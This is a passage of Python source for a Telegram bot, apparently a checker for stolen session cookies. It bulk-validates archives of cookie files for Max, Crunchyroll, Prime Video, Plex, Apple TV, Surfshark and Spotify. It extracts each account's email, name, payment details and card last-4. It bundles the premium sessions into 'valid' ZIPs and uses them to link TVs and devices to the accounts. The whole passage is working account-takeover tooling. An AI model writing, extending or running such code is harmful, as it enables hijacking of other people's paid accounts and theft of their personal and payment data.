        elapsed = int(time.time() - started_at)
        if elapsed > 0:
            text += "\n⏱ %ds elapsed — still checking…" % elapsed
        return text

    def _on_progress(done, tot, label):
        # Runs in the worker thread, so edits are scheduled onto
        # the loop. Counts are the completed results so far.
        checked = (counts["live"] + counts["expired"]
                   + counts["failed"])
        now = time.time()
        if checked < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = _progress_text()
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    async def _heartbeat():
        # Re-edit every BULK_HEARTBEAT_INTERVAL_S even when no
        # account has finished — Apple checks can take ~100s each
        # when egress flaps, and the message must visibly move
        # instead of sitting at 0/N.
        while True:
            await asyncio.sleep(BULK_HEARTBEAT_INTERVAL_S)
            now = time.time()
            if now - last_edit[0] < 10.0:
                continue
            text = _progress_text()
            if text == last_text[0]:
                continue
            last_text[0] = text
            last_edit[0] = now
            await _safe_edit(progress_msg, text, parse_mode="HTML")

    # Per-account time cap: one slow account counts as failed
    # instead of holding the batch at 0/N. A timeout is a slow
    # network, never proof the account is dead. Each account gets
    # a FRESH single-worker executor: if the check is still running
    # when the timeout fires, its thread is orphaned (daemon) and
    # the NEXT account starts immediately on its own executor. A
    # shared one-worker pool would queue every later account behind
    # the hung one and defeat the timeout -- that is the live 15/22
    # Prime hang (one slow settings page stalled the whole batch
    # with no progress edit for over a minute).
    def _check_fn(cookies):
        executor = concurrent.futures.ThreadPoolExecutor(max_workers=1)
        try:
            fut = executor.submit(cfg["check"], cookies)
            try:
                raw = fut.result(timeout=SERVICE_CHECK_TIMEOUT_S)
            except concurrent.futures.TimeoutError:
                res = {"ok": False, "verdict": "failed",
                       "detail": ("check timed out after %ds (slow "
                                  "network — not proven dead)"
                                  % SERVICE_CHECK_TIMEOUT_S),
                       "account": {}}
            except Exception as exc:  # noqa: BLE001
                res = {"ok": False, "verdict": "failed",
                       "detail": ("check crashed: %s"
                                  % type(exc).__name__),
                       "account": {}}
            else:
                res = _normalize_check_result(raw)
        finally:
            executor.shutdown(wait=False, cancel_futures=True)
        if res.get("ok"):
            counts["live"] += 1
        elif res.get("verdict") in ("cookie_expired", "expired"):
            counts["expired"] += 1
        else:
            counts["failed"] += 1
        return res

    try:
        heartbeat_task = asyncio.create_task(_heartbeat())
        try:
            result = await asyncio.to_thread(
                _run_bulk_checks_sync, accounts, _check_fn, _on_progress)
        finally:
            heartbeat_task.cancel()
            try:
                await heartbeat_task
            except asyncio.CancelledError:
                pass
    except Exception as exc:  # noqa: BLE001 - report, don't die silent
        await _safe_edit(
            progress_msg,
            "❌ %s bulk check stopped unexpectedly (%s) — send the "
            "file again." % (cfg["name"], type(exc).__name__),
            parse_mode="HTML")
        return
    results = result.get("results") or []
    live = counts["live"]
    expired = counts["expired"]
    failed = counts["failed"]
    # Free/premium status for every live account. Only premium is
    # added (stock + valid ZIP); free/unknown are shown, not added.
    statuses = [(_premium_status(cfg["key"],
                                 results[i].get("account") or {})
                 if results[i].get("ok") else None)
                for i in range(len(results))]
    premium = sum(1 for s in statuses if s is True)
    free = sum(1 for s in statuses if s is False)
    unknown = live - premium - free
    premium_accounts = [{"cookies": acc.get("cookies") or {},
                         "capture": (results[i].get("account") or {})}
                        for i, acc in enumerate(accounts)
                        if results[i].get("ok")
                        and statuses[i] is True]
    cfg["store"](context, premium_accounts)
    if premium:
        after = ("%s\n\n"
                 "Valid ZIP sent below too — %d premium cookie "
                 "file(s) + a capture per account."
                 % (cfg["code_prompt"], premium))
    else:
        after = ("No premium account was added, so there is nothing "
                 "for a TV code to try yet — send a premium "
                 "account's cookie file to continue. The free "
                 "accounts are listed in the results file below.")
    await _safe_edit(
        progress_msg,
        "<b>%s %s bulk check done</b>\n"
        "──────────────────\n"
        "<pre>%s</pre>\n"
        "Results file sent below.\n\n"
        "%s"
        % (uiformat.pe("success", "✅"), cfg["name"],
           uiformat.table_block([
               ("Checked", "%d/%d" % (total, total)),
               ("Live", "%d (Premium %d, Free %d, Unknown %d)"
                        % (live, premium, free, unknown)),
               ("Expired", str(expired)),
               ("Failed", str(failed)),
               ("Added", "%d premium" % premium),
           ]),
           after),
        parse_mode="HTML")
    stamp = time.strftime("%Y%m%d_%H%M%S")
    names = [acc.get("name") or "account %d" % (i + 1)
             for i, acc in enumerate(accounts)]
    try:
        await _reply_document_retry(
            update.message,
            io.BytesIO(
                _render_service_bulk_results(
                    cfg["name"], results, names, filename,
                    cfg["fields"], statuses).encode("utf-8")),
            filename="%s_results_%dlive_%s.txt" % (cfg["file_prefix"],
                                                  live, stamp),
            caption="%s %d live (%d premium added, %d free, %d "
                    "unknown) from %d %s accounts"
                    % (cfg["emoji_fallback"], live, premium, free,
                       unknown, total, cfg["name"]))
    except Exception:
        await _safe_edit(
            progress_msg,
            "⚠️ %s bulk check finished but the results file could "
            "not be sent (network timeout) — send the file again."
            % cfg["name"],
            parse_mode="HTML")
        return
    if premium:
        zip_bytes, zip_premium = _build_valid_zip(
            cfg, accounts, results, statuses)
        await _reply_document_retry(
            update.message,
            io.BytesIO(zip_bytes),
            filename="%s_valid_%dpremium_%s.zip" % (
                cfg["file_prefix"], zip_premium, stamp),
            caption="%s Valid %s accounts — %d premium cookie "
                    "file(s) + a capture per account"
                    % (cfg["emoji_fallback"], cfg["name"],
                       zip_premium))


# Per-service archive config for _handle_service_bulk. "cookies"
# is the session cookie name (or names — Apple accepts myacinfo
# OR media-user-token). "fields" are (label, account key) pairs
# shown for live accounts in the results file. "store" keeps the
# live accounts so a TV code can be tried on them next.
_SERVICE_ARCHIVE = {
    "max": {
        "key": "max",
        "name": "Max",
        "cookies": "st",
        "cookie_label": "st",
        "parse": maxtv.parse_max_cookies_bytes,
        "check": maxtv.check_max_session,
        "fields": [("Email", "email"), ("Full name", "full_name"),
                   ("Country", "country"), ("Plan", "plan"),
                   ("Account ID", "account_id"),
                   ("Status", "status")],
        "store": _store_max_accounts,
        "emoji_slot": "maxtv",
        "emoji_fallback": "⭐",
        "file_prefix": "max",
        "code_prompt": ("Now send the 6-digit code from your TV "
                        "(Max > Settings > Link Device) — I'll link "
                        "the TV with the first live account. Send it "
                        "fast — codes expire after a few minutes."),
        "no_session_steps": [
            "No file inside the archive has a Max session cookie.",
            "Open Max in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
    "crunchy": {
        "key": "crunchy",
        "name": "Crunchyroll",
        "cookies": "etp_rt",
        "cookie_label": "etp_rt",
        "parse": crunchy.parse_crunchy_cookies_bytes,
        "check": crunchy.check_crunchy_session,
        "fields": [("Email", "email"),
                   ("Profile", "profile_name"),
                   ("Plan", "plan"), ("Country", "country"),
                   ("Status", "status"),
                   ("Auto-renew", "auto_renew")],
        "store": _store_crunchy_accounts,
        "emoji_slot": "crunchy",
        "emoji_fallback": "🔥",
        "file_prefix": "crunchy",
        "code_prompt": ("Now send the 6-character code from your TV "
                        "(Crunchyroll > Link Device) — I'll link the "
                        "TV with the first live account. Codes "
                        "change often, so send it fast."),
        "no_session_steps": [
            "No file inside the archive has a Crunchyroll session "
            "cookie.",
            "Open Crunchyroll in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
    "primevideo": {
        "key": "primevideo",
        "name": "Prime Video",
        "cookies": "sess-at-main-av",
        "cookie_label": "sess-at-main-av",
        "parse": primevideo.parse_primevideo_cookies_bytes,
        "check": primevideo.check_one_account,
        "fields": [("Name", "name"), ("Email", "email"),
                   ("Country", "country"), ("Plan", "plan"),
                   ("Payment", "payment_detail"),
                   ("Profiles", "profile_count"),
                   ("Status", "status")],
        "store": _store_primevideo_accounts,
        "emoji_slot": "prime",
        "emoji_fallback": "👑",
        "file_prefix": "primevideo",
        "code_prompt": ("Now send the 6-character code from your TV "
                        "(Prime Video > Register Device) — I'll link "
                        "the TV with the first live account (via the "
                        "VPS). Send it fast — codes expire after a "
                        "few minutes."),
        "no_session_steps": [
            "No file inside the archive has a Prime Video session "
            "cookie.",
            "Open Prime Video in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
    "plex": {
        "key": "plex",
        "name": "Plex",
        "cookies": "plex_tv_auth",
        "cookie_label": "plex_tv_auth",
        "parse": plex.parse_plex_cookies_bytes,
        "check": plex.check_one_account,
        "fields": [("Username", "username"), ("Email", "email"),
                   ("Plan", "plan"), ("Country", "country"),
                   ("Status", "status")],
        "store": _store_plex_accounts,
        "emoji_slot": "plex",
        "emoji_fallback": "🎬",
        "file_prefix": "plex",
        "code_prompt": ("Now send the 4-character code from your TV "
                        "(Plex > Link with Plex) — I'll log the TV "
                        "in with the first live account. Send it "
                        "fast — codes expire after about 10 minutes."),
        "no_session_steps": [
            "No file inside the archive has a Plex session cookie.",
            "Open Plex (plex.tv) in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
    "apple": {
        "key": "apple",
        "name": "Apple TV",
        "cookies": ("myacinfo", "media-user-token"),
        "cookie_label": "myacinfo",
        "parse": apple.parse_apple_cookies_bytes,
        "check": apple.check_one_account,
        "fields": [("Email", "email"),
                   ("Full name", "full_name"),
                   ("Apple ID", "apple_id"),
                   ("Country", "country"), ("Plan", "plan"),
                   ("Apple TV+", "apple_tv_plus"),
                   ("Status", "subscription_status"),
                   ("Renews", "renews_at")],
        "store": _store_apple_accounts,
        "emoji_slot": "appletv",
        "emoji_fallback": "📺",
        "file_prefix": "apple",
        "code_prompt": ("Now send the TV activation code from your "
                        "TV (4–8 characters, from link.apple.com) — "
                        "I'll log the TV in with the first live "
                        "account. Send it fast — codes expire after "
                        "a few minutes."),
        "no_session_steps": [
            "No file inside the archive has an Apple session cookie.",
            "Open tv.apple.com in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
    "surfshark": {
        "key": "surfshark",
        "name": "Surfshark",
        "cookies": ("_sstk", "_ssrtk"),
        "cookie_label": "_sstk / _ssrtk",
        "parse": surfshark.parse_surfshark_cookies_bytes,
        "check": surfshark.check_one_account,
        "fields": [("Email", "email"),
                   ("Plan", "plan"),
                   ("Status", "subscription_status"),
                   ("Expires", "expires_at"),
                   ("Card last-4", "card_last4"),
                   ("Devices", "device_count")],
        "store": _store_surfshark_accounts,
        "emoji_slot": "surfshark",
        "emoji_fallback": "🛡",
        "file_prefix": "surfshark",
        "code_prompt": ("Now send the 6-character DEVICE login code "
                        "from my.surfshark.com (open a logged-in "
                        "Surfshark app → Settings → My account → "
                        "Enter login code) — I'll approve it with "
                        "the first live account and the device is "
                        "then logged in. This is NOT a TV code. Max "
                        "3 accounts per code. Codes expire after 5 "
                        "minutes, send it fast."),
        "no_session_steps": [
            "No file inside the archive has a Surfshark session "
            "cookie.",
            "Open my.surfshark.com in your browser while logged in.",
            "Export the cookies (Cookie-Editor / EditThisCookie → "
            "Export as .txt or .json).",
            "Send the exported file here (a .zip of cookie files "
            "works too).",
            "Do NOT log out — logging out invalidates the session.",
        ],
    },
}


async def _handle_spotify_load(update: Update, context, data, filename):
    """Spotify check mode: single file OR archive of cookie files.

    Single file: parse, check the session, show the full capture
    (unchanged behaviour). Archive (.zip/.rar/.7z): extract every
    member, keep the ones with an sp_dc session cookie, check them
    all with one progress message and send a results file (the
    Netflix bulk-check flow). The "no session" error fires ONLY
    when no file in the upload has sp_dc.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "🎵 Checking your Spotify session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        kept = await asyncio.to_thread(_parse_spotify_members, members)
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Spotify", "sp_dc",
                    steps_hint=[
                        "No file inside %s has an sp_dc session "
                        "cookie." % (filename or "the archive"),
                        "Open Spotify in your browser while logged "
                        "in.",
                        "Export the cookies (Cookie-Editor / "
                        "EditThisCookie → Export as .txt or .json).",
                        "Send the exported file here (a .zip of "
                        "cookie files works too).",
                        "Do NOT log out — logging out invalidates "
                        "the sp_dc cookie.",
                    ]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {}}
                    for _name, cookies in kept]
        names = [name for name, _cookies in kept]
        await _handle_spotify_bulk(update, context, accounts, names,
                                   filename)
        return
    try:
        cookies = await asyncio.to_thread(
            spotify.parse_spotify_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a "
                         "Spotify cookie export (.txt) again.")
        return
    if not (cookies or {}).get("sp_dc"):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card(
                "Spotify", "sp_dc",
                steps_hint=[
                    "Open Spotify in your browser while logged in.",
                    "Export the cookies (Cookie-Editor / "
                    "EditThisCookie → Export as .txt or .json).",
                    "Send the exported file here.",
                    "Do NOT log out — logging out invalidates the "
                    "sp_dc cookie.",
                ]),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(spotify.check_one_account, cookies)
    if result.get("ok"):
        await _safe_edit(
            progress_msg,
            spotify.format_spotify_success(result.get("account") or {}),
            parse_mode="HTML")
    else:
        await _safe_edit(
            progress_msg,
            spotify.format_spotify_failure(
                result.get("verdict") or "failed",
                result.get("detail") or ""),
            parse_mode="HTML")


async def _handle_primevideo_load(update: Update, context, data, filename):
    """Prime Video TV-login mode: a cookie file or an archive of
    cookie files.

    Single file: the cookie file (the parser is defensive —
    exports arrive scattered/messy) is checked against Prime
    Video's config + getProfiles + settings/devices, the full
    capture is shown, and the account is kept so a TV code can be
    tried on it (via CBL on the VPS). Archive: the members are
    parsed one by one, only files with a ``sess-at-main-av``
    session cookie are kept and checked in bulk (one progress
    message + a results file + a valid ZIP of the premium
    accounts). The "no session" error fires only when NO file has
    a session cookie. Only premium / with-plan accounts are added.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "🎬 Checking your Prime Video session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["primevideo"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Prime Video", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            primevideo.parse_primevideo_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a "
                         "Prime Video cookie export (.txt) again.")
        return
    if not (cookies or {}).get("sess-at-main-av"):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card(
                "Prime Video", "sess-at-main-av"),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(primevideo.check_one_account, cookies)
    if result.get("ok"):
        cap = result.get("account") or {}
        label = cap.get("name") or cap.get("account_name") or "1 account"
        status = _premium_status("primevideo", cap)
        await _safe_edit(
            progress_msg,
            primevideo.format_primevideo_success(cap),
            parse_mode="HTML")
        if status is True:
            _store_primevideo_accounts(context, [{"cookies": cookies,
                                                  "capture": cap}])
            await _reply_text_retry(update.message,
                "✅ Prime Video account loaded (%s).\n\n"
                "Now send the 6-character code from your TV and I'll log "
                "it in (the code is tried on the VPS, where Amazon is "
                "reachable). Send it fast — codes expire after a few "
                "minutes." % label)
        else:
            # Free — shown with its status, never added.
            loaded = len(context.user_data.get(
                "primevideo_valid_accounts") or [])
            status_label = ("FREE" if status is False
                            else "PLAN UNKNOWN")
            icon = "🆓" if status is False else "❓"
            await _reply_text_retry(update.message,
                "%s Prime Video session checked (%s) — %s account, "
                "not added.\n\n"
                "Only premium/with-plan accounts are added for TV "
                "login.%s"
                % (icon, label, status_label,
                   (" You still have %d premium account(s) loaded — "
                    "send the TV code to use those." % loaded)
                   if loaded else
                   " Send a premium account's cookie file to "
                   "continue."))
    else:
        await _safe_edit(
            progress_msg,
            primevideo.format_primevideo_failure(
                result.get("verdict") or "failed", 1, 1,
                result.get("detail") or ""),
            parse_mode="HTML")


async def _handle_primevideo_code(update: Update, context, code):
    """A Prime Video TV code arrived: try the loaded accounts, one
    by one, executing each CBL attempt on the VPS."""
    accounts = context.user_data.get("primevideo_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            primevideo.format_primevideo_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), primevideo.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        primevideo.format_primevideo_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(tried, tot, label):
        # Runs in the worker thread (try_primevideo_login_vps runs
        # via to_thread), so edits must be scheduled onto the loop.
        now = time.time()
        if now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = primevideo.format_primevideo_progress(tried, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        primevideo.try_primevideo_login_vps, code, accounts, _on_progress)
    if result["ok"]:
        await _safe_edit(
            progress_msg,
            primevideo.format_primevideo_success(result["account"]),
            parse_mode="HTML")
    else:
        await _safe_edit(
            progress_msg,
            primevideo.format_primevideo_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


async def _edit_or_send_file(progress_msg, msg, text, short_text,
                             filename, caption):
    """Show a long capture: edit it in place when it fits Telegram's
    4,096-char message limit, else edit a short summary and send
    the full text as a file. Never truncate silently.
    """
    if len(text) <= TELEGRAM_MAX_MESSAGE:
        await _safe_edit(progress_msg, text, parse_mode="HTML")
        return
    await _safe_edit(progress_msg, short_text, parse_mode="HTML")
    await _reply_document_retry(msg,
        document=io.BytesIO(text.encode("utf-8")),
        filename=filename, caption=caption)


async def _handle_plex_load(update: Update, context, data, filename):
    """Plex TV-login mode: a cookie file or an archive of cookie
    files.

    Single file: the cookie file (the parser is defensive —
    exports arrive scattered/messy) is checked against
    plex.tv/api/v2/user, the full capture is shown (as a file when
    it exceeds Telegram's message limit), then the 4-character TV
    code is asked for. Archive: the members are parsed one by one,
    only files with a ``plex_tv_auth`` session cookie are kept and
    checked in bulk (one progress message + a results file + a
    valid ZIP of the premium accounts). The "no session" error
    fires only when NO file has a session cookie. Only premium /
    with-plan accounts are added.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "🎬 Checking your Plex session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["plex"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Plex", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            plex.parse_plex_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a "
                         "Plex cookie export (.txt) again.")
        return
    if not (cookies or {}).get("plex_tv_auth"):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card(
                "Plex", "plex_tv_auth",
                steps_hint=[
                    "Open Plex (plex.tv) in your browser while "
                    "logged in.",
                    "Export the cookies (Cookie-Editor / "
                    "EditThisCookie → Export as .txt or .json).",
                    "Send the exported file here.",
                    "Do NOT log out — logging out invalidates the "
                    "plex_tv_auth cookie.",
                ]),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(plex.check_one_account, cookies)
    if not result.get("ok"):
        detail = result.get("detail") or "session rejected"
        if result.get("verdict") == "blocked":
            text = ("❌ Plex check blocked here: %s\n\n"
                    "This is an infra/proxy block on the Plex "
                    "endpoint, not proof the cookie is dead. Retry "
                    "later or from a network without that block."
                    % detail)
        else:
            text = "❌ Plex session not usable: %s" % detail
        await _safe_edit(progress_msg, text)
        return
    cap = result.get("account") or {}
    label = cap.get("email") or cap.get("username") or "1 account"
    plan = cap.get("plan")
    status = _premium_status("plex", cap)
    if status is True:
        _store_plex_accounts(context, [{"cookies": cookies,
                                        "capture": cap}])
        prompt = ("\n\nNow send the 4-character code from your TV and "
                  "I'll log it in. Send it fast — the code expires "
                  "after about 10 minutes.")
        short = ("✅ Plex account loaded (%s%s).\n\n"
                 "The full capture is in the file below — it is too "
                 "long for one message.%s"
                 % (uiformat.safe(label),
                    (" — %s" % uiformat.safe(plan)) if plan else "",
                    prompt))
    else:
        # Free / plan unknown — shown with its status, never added.
        loaded = len(context.user_data.get("plex_valid_accounts")
                     or [])
        status_label = "FREE" if status is False else "PLAN UNKNOWN"
        icon = "🆓" if status is False else "❓"
        prompt = (
            "\n\n%s This is a %s account — not added. Only "
            "premium/with-plan accounts are added for TV login.%s"
            % (icon, status_label,
               (" You still have %d premium account(s) loaded — "
                "send the TV code to use those." % loaded)
               if loaded else
               " Send a premium account's cookie file to continue."))
        short = (
            "%s Plex session checked (%s%s) — %s account.\n\n"
            "The full capture is in the file below — it is too "
            "long for one message.%s"
            % (icon, uiformat.safe(label),
               (" — %s" % uiformat.safe(plan)) if plan else "",
               status_label, prompt))
    full = plex.format_plex_success(cap) + prompt
    stamp = time.strftime("%Y%m%d_%H%M%S")
    await _edit_or_send_file(
        progress_msg, update.message, full, short,
        "plex_capture_%s.txt" % stamp,
        "🎬 Full Plex capture — %s" % label)


async def _handle_plex_code(update: Update, context, code):
    """A Plex TV code arrived: try the loaded accounts, one by one."""
    accounts = context.user_data.get("plex_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            plex.format_plex_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), plex.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        plex.format_plex_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(tried, tot, label):
        # Runs in the worker thread (try_plex_login runs via
        # to_thread), so edits must be scheduled onto the loop.
        now = time.time()
        if now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = plex.format_plex_progress(tried, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        plex.try_plex_login, code, accounts, _on_progress)
    if result["ok"]:
        account = result["account"] or {}
        full = plex.format_plex_success(account)
        label = (account.get("email") or account.get("username")
                 or "Plex account")
        short = ("✅ <b>Plex TV linked!</b>\n\n"
                 "Linked as %s (tried %d account(s)). The full "
                 "capture is in the file below — it is too long for "
                 "one message."
                 % (uiformat.safe(label), result["tried"]))
        stamp = time.strftime("%Y%m%d_%H%M%S")
        await _edit_or_send_file(
            progress_msg, update.message, full, short,
            "plex_capture_%s.txt" % stamp,
            "🎬 Full Plex capture — %s" % label)
    else:
        await _safe_edit(
            progress_msg,
            plex.format_plex_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


async def _handle_apple_load(update, context, data, filename):
    """Apple TV-login mode: a cookie file or an archive of cookie
    files.

    Single file: the Apple cookie file (it must contain the
    ``myacinfo`` session cookie and/or ``media-user-token``) is
    parsed, the session is checked and the full capture shown,
    then the TV code is asked for. Archive: the members are parsed
    one by one, only files with an Apple session cookie are kept
    and checked in bulk (one progress message + a results file).
    The "no session" error fires only when NO file has a session
    cookie.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "🍎 Checking your Apple TV session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["apple"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Apple TV", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            apple.parse_apple_cookies_bytes, data)
    except Exception:
        await _safe_edit(
            progress_msg,
            "❌ Could not read that file — send an Apple cookie "
            "export (.txt) again.")
        return
    if not apple.validate_cookies(cookies):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card("Apple TV", "myacinfo",
                                     steps_hint=[
                                         "Open tv.apple.com in your "
                                         "browser while logged in.",
                                         "Export the cookies "
                                         "(Cookie-Editor / "
                                         "EditThisCookie → Export as "
                                         ".txt or .json).",
                                         "Send the exported file here.",
                                         "Do NOT log out — logging out "
                                         "invalidates the session.",
                                     ]),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(apple.check_one_account, cookies)
    if not result.get("ok"):
        if result.get("verdict") == "blocked":
            await _safe_edit(
                progress_msg,
                "⚠️ Apple is blocking the check right now "
                "(endpoint blocked). Try again in a bit — the "
                "session itself may still be fine.")
        else:
            await _safe_edit(
                progress_msg,
                "❌ That Apple session is not usable (%s). "
                "Re-export the cookies while logged in on "
                "tv.apple.com and try again."
                % (result.get("detail") or "dead"))
        return
    cap = result.get("account") or {}
    label = cap.get("email") or cap.get("full_name") or "1 account"
    plan = cap.get("plan")
    status = _premium_status("apple", cap)
    if status is True:
        # Premium — the only kind added for TV login.
        _store_apple_accounts(
            context, [{"cookies": cookies, "capture": cap}])
        prompt = (
            "\n\nNow send the TV activation code from your TV (4–8 "
            "characters, from link.apple.com) and I'll log it in. "
            "Send it fast — codes expire after a few minutes.")
        short = (
            "✅ Apple TV account loaded (%s%s).\n\n"
            "The full capture is in the file below — it is too "
            "long for one message.%s"
            % (uiformat.safe(label),
               (" — plan: %s" % uiformat.safe(plan)) if plan else "",
               prompt))
    else:
        # Free / plan unknown — shown with its status, never added.
        loaded = len(context.user_data.get("apple_valid_accounts")
                     or [])
        status_label = "FREE" if status is False else "PLAN UNKNOWN"
        icon = "🆓" if status is False else "❓"
        prompt = (
            "\n\n%s This is a %s account — not added. Only "
            "premium/with-plan accounts are added for TV login.%s"
            % (icon, status_label,
               (" You still have %d premium account(s) loaded — "
                "send the TV code to use those." % loaded)
               if loaded else
               " Send a premium account's cookie file to continue."))
        short = (
            "%s Apple TV session checked (%s%s) — %s account.\n\n"
            "The full capture is in the file below — it is too "
            "long for one message.%s"
            % (icon, uiformat.safe(label),
               (" — plan: %s" % uiformat.safe(plan)) if plan else "",
               status_label, prompt))
    full = apple.format_apple_success(cap) + prompt
    stamp = time.strftime("%Y%m%d_%H%M%S")
    await _edit_or_send_file(
        progress_msg, update.message, full, short,
        "apple_capture_%s.txt" % stamp,
        "🍎 Full Apple TV capture — %s" % label)


async def _handle_apple_code(update, context, code):
    """An Apple TV activation code arrived: try the loaded accounts,
    one by one (max 30 per code), one progress message, stop at the
    first success, full-capture success message.
    """
    accounts = context.user_data.get("apple_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            apple.format_apple_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), apple.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        apple.format_apple_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(done, tot, label):
        now = time.time()
        if done < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = apple.format_apple_progress(done, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        apple.try_apple_tv_login, code, accounts, _on_progress)
    if result["ok"]:
        account = result["account"] or {}
        full = apple.format_apple_success(account)
        label = (account.get("email") or account.get("full_name")
                 or "Apple TV account")
        short = (
